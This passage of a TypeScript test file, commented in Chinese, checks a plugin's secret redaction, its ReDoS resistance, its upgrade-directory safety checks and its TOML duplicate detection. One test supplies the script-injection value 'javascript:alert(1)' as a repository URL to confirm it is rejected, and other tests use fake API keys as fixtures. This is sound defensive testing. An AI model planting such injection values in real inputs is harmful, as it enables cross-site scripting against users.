  assert.ok(!prefixed.includes('AKIAABCDEFGHIJKLMNOP'), 'AKIA Access Key 必须脱敏');

  const winPath = redactSensitiveText('c:\\users\\Alice Smith\\project\\file.txt');
  assert.ok(!winPath.includes('Alice Smith'), 'Windows 用户名路径应不区分大小写并支持含空格段');
  assert.ok(winPath.includes('<USER>'), 'Windows 用户名应替换为 <USER>');

  const ipv6 = redactSensitiveText('fe80::1 与 2001:db8::1 与 ::1');
  assert.ok(!ipv6.includes('fe80::1'), '非环回 IPv6 必须脱敏');
  assert.ok(!ipv6.includes('2001:db8::1'), '公网 IPv6 必须脱敏');
  assert.ok(ipv6.includes('::1'), 'IPv6 环回地址 ::1 必须保留');

  // 7c. javascript: repoUrl 必须拒绝；version / adapter.id / displayName 也要脱敏
  const badDraft = buildBugReportDraft({
    version: '0.2.0',
    title: '危险协议测试',
    repoUrl: 'javascript:alert(1)',
    adapters: [],
  });
  assert.equal(badDraft.githubIssueUrl, undefined, 'javascript: repoUrl 必须被拒绝');

  const versionSecret = 'sk-versionsecret1234567890';
  const adapterSecret = 'sk-adaptersecret1234567890';
  const draft2 = buildBugReportDraft({
    version: `0.2.0 ${versionSecret}`,
    repoUrl: 'https://github.com/example/agent-pinhaofan',
    adapters: [
      {
        id: `adapter-${adapterSecret}`,
        displayName: 'C:\\Users\\alice\\bin\\tool.cmd',
        executionMode: 'local',
        available: true,
        registered: true,
        capabilities: {
          streaming: true,
          resume: false,
          review: false,
          metrics: true,
          thinking: false,
        },
      },
    ],
  });
  assert.ok(!draft2.markdown.includes(versionSecret), 'params.version 必须经过 redact()');
  assert.ok(!draft2.markdown.includes(adapterSecret), 'adapter.id 必须经过 redact()');
  assert.ok(!draft2.markdown.includes('alice'), 'adapter.displayName 必须经过 redact()');
  assert.ok(!draft2.title.includes(versionSecret), '默认标题中的版本号必须脱敏');

  // 7d. ReDoS 防护：50000 字符恶意输入必须远低于 100ms
  const bigInput = 'A'.repeat(50000);
  const startedAt = Date.now();
  const bigRedacted = redactSensitiveText(bigInput);
  const elapsedMs = Date.now() - startedAt;
  assert.equal(bigRedacted, bigInput, '纯字母长输入不应被误改');
  assert.ok(elapsedMs < 100, `50000 字符输入脱敏耗时 ${elapsedMs}ms，要求 < 100ms`);
});

/* ------------------ 测试 8：升级目录重叠与非法目录拒绝 ------------------ */

test('8. applyLocalPluginUpgrade 拒绝源/目标目录相同、相互嵌套与非法目录', () => {
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'pinhaofan-phase9-upgrade-guard-'));
  try {
    const repoDir = path.join(tmpRoot, 'source-repo');
    writeFixture(repoDir, 'dist/server.mjs', '// GUARD_SERVER\n');
    writeFixture(repoDir, 'dist/index.html', '<!doctype html><!-- GUARD_UI -->\n');
    writeFixture(
      repoDir,
      'plugin/plugin.json',
      JSON.stringify({ name: 'agent-pinhaofan', version: '0.2.0' }, null, 2),
    );

    // 8a. sourceRepoDir === pluginDir
    const sameDir = applyLocalPluginUpgrade({
      sourceRepoDir: repoDir,
      pluginDir: repoDir,
      activeRunningCount: 0,
    });
    assert.equal(sameDir.ok, false, '源目录与插件目录相同必须拒绝');
    assert.match(sameDir.message, /相同|嵌套|不能/, '应说明目录重叠原因');

    // 8b. pluginDir 位于 sourceRepoDir 内部
    const nestedTarget = applyLocalPluginUpgrade({
      sourceRepoDir: repoDir,
      pluginDir: path.join(repoDir, 'installed-plugin'),
      activeRunningCount: 0,
    });
    assert.equal(nestedTarget.ok, false, '插件目录嵌套在源目录内部必须拒绝');
    assert.match(nestedTarget.message, /相同|嵌套|不能/, '应说明目录嵌套原因');

    // 8c. sourceRepoDir 位于 pluginDir 内部
    const outerPluginDir = path.join(tmpRoot, 'outer-plugin');
    const nestedSourceDir = path.join(outerPluginDir, 'source-repo');
    writeFixture(nestedSourceDir, 'dist/server.mjs', '// GUARD_SERVER_2\n');
    writeFixture(nestedSourceDir, 'dist/index.html', '<!doctype html><!-- GUARD_UI_2 -->\n');
    writeFixture(nestedSourceDir, 'plugin/plugin.json', '{"name":"agent-pinhaofan"}');
    const reverseNested = applyLocalPluginUpgrade({
      sourceRepoDir: nestedSourceDir,
      pluginDir: outerPluginDir,
      activeRunningCount: 0,
    });
    assert.equal(reverseNested.ok, false, '源目录嵌套在插件目录内部必须拒绝');

    // 8d. Windows 下相同目录仅大小写不同也必须拒绝
    if (process.platform === 'win32') {
      const caseOnly = applyLocalPluginUpgrade({
        sourceRepoDir: repoDir,
        pluginDir: repoDir.toUpperCase(),
        activeRunningCount: 0,
      });
      assert.equal(caseOnly.ok, false, 'Windows 下大小写不同的相同目录也必须拒绝');
    }

    // 8e. 非法目录：空路径 / 源不存在 / 源不是目录 / 目标是文件
    const emptySource = applyLocalPluginUpgrade({
      sourceRepoDir: '',
      pluginDir: path.join(tmpRoot, 'target-empty'),
      activeRunningCount: 0,
    });
    assert.equal(emptySource.ok, false, '空源目录参数必须拒绝');

    const missingSource = applyLocalPluginUpgrade({
      sourceRepoDir: path.join(tmpRoot, 'missing-repo'),
      pluginDir: path.join(tmpRoot, 'target-missing'),
      activeRunningCount: 0,
    });
    assert.equal(missingSource.ok, false, '不存在的源目录必须拒绝');

    const fileSource = writeFixture(tmpRoot, 'file-as-source', 'not a dir\n');
    const sourceIsFile = applyLocalPluginUpgrade({
      sourceRepoDir: fileSource,
      pluginDir: path.join(tmpRoot, 'target-file-source'),
      activeRunningCount: 0,
    });
    assert.equal(sourceIsFile.ok, false, '源路径是文件时必须拒绝');

    const targetIsFile = writeFixture(tmpRoot, 'file-as-target', 'not a dir\n');
    const badTarget = applyLocalPluginUpgrade({
      sourceRepoDir: repoDir,
      pluginDir: targetIsFile,
      activeRunningCount: 0,
    });
    assert.equal(badTarget.ok, false, '插件目录路径是文件时必须拒绝');
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }
});

/* ------------------ 测试 9：install.mjs TOML 查重（带引号表头与行内表） ------------------ */

test('9. install.mjs 风格 TOML 查重同时识别带引号表头与行内表，防止写出重复非法 TOML', async () => {
  const installModuleUrl = new URL('../scripts/install.mjs', import.meta.url).href;
  const installModule = (await import(installModuleUrl)) as {
    hasCodexServerSection?: (content: string) => boolean;
  };
  assert.equal(
    typeof installModule.hasCodexServerSection,
    'function',
    'install.mjs 应导出 hasCodexServerSection 供回归验证',
  );
  const hasCodexServerSection = installModule.hasCodexServerSection!;

  const positives = [
    '[mcp_servers.agent_pinhaofan]\ncommand = "node"',
    '[mcp_servers."agent_pinhaofan"]\ncommand = "node"',
    "[mcp_servers.'agent_pinhaofan']\ncommand = \"node\"",
    'mcp_servers.agent_pinhaofan = { command = "node", args = [] }',
    'mcp_servers."agent_pinhaofan" = { command = "node", args = [] }',
    "mcp_servers.'agent_pinhaofan' = { command = \"node\" }",
  ];
  for (const content of positives) {
    assert.equal(
      hasCodexServerSection(content),
      true,
      `应识别已配置段: ${content.split('\n')[0]}`,
    );
  }

  const negatives = [
    '',
    '[mcp_servers.other]\ncommand = "node"',
    'server_name = "agent_pinhaofan"',
    '# [mcp_servers.agent_pinhaofan]',
    'mcp_servers.agent_pinhaofan_extra = { command = "node" }',
  ];
  for (const content of negatives) {
    assert.equal(
      hasCodexServerSection(content),
      false,
      `不应误判为已配置: ${content}`,
    );
  }
});
